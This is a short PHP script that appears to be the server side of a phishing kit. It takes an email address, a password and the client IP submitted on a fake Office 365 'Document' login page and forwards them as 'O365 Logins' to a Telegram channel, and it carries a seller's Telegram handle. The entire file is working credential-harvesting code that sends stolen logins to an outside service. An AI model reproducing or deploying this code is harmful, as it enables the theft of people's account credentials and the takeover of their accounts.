<?php
// Include the config file
require_once 'config.php';

// Get form data
$email = isset($_POST['ai']) ? $_POST['ai'] : '';
$password = isset($_POST['pr']) ? $_POST['pr'] : '';
$userip = isset($_POST['userip']) ? $_POST['userip'] : '';

// Validate input
if (empty($email) || empty($password)) {
    http_response_code(400);
    echo json_encode(['error' => 'Email and password are required']);
    exit;
}

// Create message for Telegram
$message = "====== Document O365 Logins =======\n";
$message .= "Email: " . urlencode($email) . "\n";
$message .= "Passwd: " . urlencode($password) . "\n";
$message .= "Client IP: " . urlencode($userip) . "\n";
$message .= "====== Telegram: @Source_Code03 =======";

// Send to Telegram
$result = sendToTelegram($message);

if ($result) {
    echo json_encode(['success' => true]);
} else {
    echo json_encode(['success' => false, 'error' => 'Failed to send to Telegram']);
}
?>